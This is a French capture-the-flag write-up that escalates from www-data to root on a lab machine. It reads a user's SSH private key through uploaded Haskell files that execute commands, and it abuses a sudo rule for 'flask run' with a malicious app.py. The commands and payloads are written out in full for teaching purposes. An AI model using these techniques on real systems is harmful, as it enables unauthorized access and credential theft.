> ![Fun with Functional #2](/screenshots/fun_with_functional_2/fun_with_functional_2.png)

# Challenge Fun With Functional #2

**Difficulté :** Easy
**Objectif :** récupérer `root.txt`
**Catégorie :** Injection
**Point de départ :** exécution de commande arbitraire en tant que `www-data` via l'upload de fichiers Haskell ([obtenu Fun With Functional #1](/injection/fun_with_functional.md))

## Techniques utilisées

- Connexion VPN au lab
- Exécution de code à distance (RCE) réutilisée pour l'énumération locale
- Récupération et exploitation d'une clé privée SSH
- Élévation de privilèges via une règle `sudo` mal configurée (`flask run`)
- Détournement du mécanisme d'import Python (exécution de code au niveau supérieur d'un fichier)

## Outils utilisés

- OpenVPN
- Exegol (environnement de pentest conteneurisé)
- nano
- curl
- ssh
- flask (commande autorisée en sudo, détournée)

## Étapes réalisées

### Connexion au VPN

Connexion au réseau du lab via OpenVPN à l'aide du fichier de
configuration fourni par la plateforme.

```
sudo openvpn --config NOMVPN.ovpn
```

- `sudo` : nécessaire pour créer l'interface réseau virtuelle (tun/tap).
- `--config NOMVPN.ovpn` : fichier de configuration OpenVPN fourni par la plateforme, à remplacer par le nom réel du fichier.

Le terminal est resté ouvert tant que la connexion VPN devait rester active.

### Lancement de l'environnement Exegol

Exegol est un environnement de pentest conteneurisé (basé sur Docker) qui embarque les outils nécessaires (nmap, gobuster, ffuf, etc.).

```
exegol start NOMCHOISI
```

- `NOMCHOISI` : nom donné au conteneur Exegol.

Cette commande ouvre un shell interactif à l'intérieur de l'environnement Exegol, dans lequel toutes les commandes suivantes ont été exécutées.


### 1. Vérifier les droits sudo de `www-data`

Modification du fichier hashell `.hs` :

```
nano test.hs
```

```haskell
import System.Process

main = do
    output <- readProcess "sudo" ["-l"] ""
    putStrLn output
```
> ![Hs](/screenshots/fun_with_functional_2/hs_1.png)

- `readProcess "sudo" ["-l"] ""` exécute `sudo -l`, commande qui liste les droits sudo accordés à l'utilisateur courant (`www-data`)

```
cat test.hs
```
> ![Cat test](/screenshots/fun_with_functional_2/cat_test.png)

- `cat test.hs` affiche le contenu du fichier pour vérification avant envoi.

Envoi du fichier au serveur :

```
curl -v -F "file=@test.hs" http://IP:5001/homework
```

- `-F "file=@test.hs"` envoie le fichier `test.hs` en upload (`multipart/form-data`) dans le champ `file`.
Le serveur répond par une redirection (302) vers `/uploads/test.hs`, indiquant que le fichier a été pris en charge côté serveur.

Récupération du résultat :

```
curl -v http://IP:5001/uploads/test.hs
```

**Résultat :** échec. `sudo -l` renvoie une erreur indiquant qu'un
terminal est requis pour saisir un mot de passe et qu'aucun mot de
passe n'est configuré. 
Confirme que `www-data` n'a pas de droit sudo sans mot de passe configuré.



### 2. Dossier `.ssh` de `prof`

Modification du script `.hs` :

```
nano test.hs
```

```haskell
import System.Process

main = do
    output <- readProcess "ls" ["-la", "/home/prof/.ssh"] ""
    putStrLn output
```

- `readProcess "ls" ["-la", "/home/prof/.ssh"] ""` exécute `ls -la`  sur le répertoire `.ssh` de l'utilisateur `prof`, repéré lors de l'énumération menant à `user.txt`.

```
cat test.hs
```

Vérification du contenu du fichier avant envoi.

Envoi du fichier au serveur :

```
curl -v -F "file=@test.hs" http://IP:5001/homework
```

Récupération du résultat :

```
curl -v http://IP:5001/uploads/test.hs
```

**Résultat :** une clé privée `id_rsa` est repérée, appartenant à
`prof`, avec des permissions `rw-r--r--`, donc lisible par `www-data`.

### 3. Récupérer la clé privée

Modification du script `.hs` :

```
nano test.hs
```

```haskell
import System.Process

main = do
    output <- readProcess "cat" ["/home/prof/.ssh/id_rsa"] ""
    putStrLn output
```

- `readProcess "cat" ["/home/prof/.ssh/id_rsa"] ""` exécute `cat` sur
  le fichier de clé privée repéré à l'étape précédente, afin d'en
  afficher le contenu complet.

```
cat test.hs
```

Vérification du contenu du fichier avant envoi.

Envoi du fichier au serveur :

```
curl -v -F "file=@test.hs" http://IP:5001/homework
```

Récupération du résultat :

```
curl -v http://IP:5001/uploads/test.hs
```

**Résultat :** 
> ![CLé privé](/screenshots/fun_with_functional_2/key.png)

La clé privée `id_rsa` est récupérée depuis `-----BEGIN RSA PRIVATE KEY-----` jusqu'à `-----END RSA PRIVATE KEY-----`.

### 4. Sauvegarder la clé privée

```
nano prof_id_rsa
```

Le contenu de la clé privée est collé dans ce fichier local.

Vérification du fichier :

```
cat prof_id_rsa
```

### 5. Tentative de connexion SSH

```
ssh -i prof_id_rsa prof@IP
```

- `-i prof_id_rsa` indique à SSH d'utiliser ce fichier comme clé   privée d'authentification pour se connecter en tant que `prof`.

**Résultat (failed):** 
> ![SSH](/screenshots/fun_with_functional_2/ssh_failed.png)

SSH refuse d'utiliser la clé, trop
permissive (`Permissions 0660 for 'prof_id_rsa' are too open`), exige un mot de passe.

### 6. Modifier permissions prof_id_rsa

```
chmod 600 prof_id_rsa
```

- `chmod 600` restreint les permissions du fichier en lecture/écriture au propriétaire.

### 7. Vérifier permissions

```
ls -la prof_id_rsa
```

Confirme que les permissions affichées sont bien `-rw-------`.

> ![Ls -la](/screenshots/fun_with_functional_2/ls_la_prof.png)

### 8. Connexion SSH

```
ssh -i prof_id_rsa prof@IP
```

**Résultat :** 
> ![SSH](/screenshots/fun_with_functional_2/ssh_prof.png)

Connexion en tant que `prof`, avec shell interactif sur la machine `lambda`.

### 9. Vérifier droits sudo de prof

```
sudo -l
```

**Résultat :**
> ![Sudo](/screenshots/fun_with_functional_2/sudo_prof.png)

```
User prof may run the following commands on lambda:
    (root) NOPASSWD: /usr/local/bin/flask run
```

→ `prof` peut exécuter `/usr/local/bin/flask run` en tant que `root`,
sans mot de passe.

### 10. Étudier la commande autorisée

```
flask run --help
```
> ![flask run](/screenshots/fun_with_functional_2/help_flask.png)

Cette commande affiche les options disponibles pour `flask run`.
Aucune option ne permet de spécifier le fichier à charger.
En l'absence d'indication explicite, Flask recherche un fichier `app.py` (ou `wsgi.py`) dans le répertoire courant.

**Faille observée :** 
En Python, tout code écrit au niveau supérieur d'un fichier s'exécute automatiquement dès l'import de ce fichier (avant que Flask tente de lancer
une application). 

Il est possible de placer un fichier `app.py` malveillant dans un répertoire contrôlé, puis  d'exécuter `sudo flask run` depuis
ce répertoire pour faire exécuter ce fichier avec les privilèges de
`root`.

### 11. Création d'un répertoire de travail

```
mkdir /tmp/privesc
cd /tmp/privesc
nano app.py
```

- `mkdir /tmp/privesc` crée un répertoire accessible en écriture par `prof`.
- `cd /tmp/privesc` s'y positionne, de façon à ce que `flask run`, lancé depuis ce répertoire, y recherche son fichier d'application.
- `nano app.py` permet de créer le fichier qui sera importé par Flask.

Contenu du script Python :
> ![script python](/screenshots/fun_with_functional_2/script_python.png)

```
import os
os.system("cat /root/root.txt")
```

- `os.system("cat /root/root.txt")` exécute la commande système
  `cat /root/root.txt` avec les privilèges du processus qui importe ce fichier

### 12. Exécution en tant que root

```
sudo /usr/local/bin/flask run
```

> ![sudo flask](/screenshots/fun_with_functional_2/sudo_flask.png)


**Résultat :**

```
{EPI-masked-flag}
```

## Conclusion

L'accès `root` a été obtenu par abus d'une règle sudo autorisant l'exécution de `flask run` sans mot de passe. 
En l'absence d'option permettant de restreindre le fichier chargé, et le répertoire de travail n'étant pas réinitialisé par `sudo`, il a été possible de placer un fichier Python malveillant dans un répertoire contrôlé et de faire exécuter son code par Flask avec les privilèges de `root`, dès l'import du module.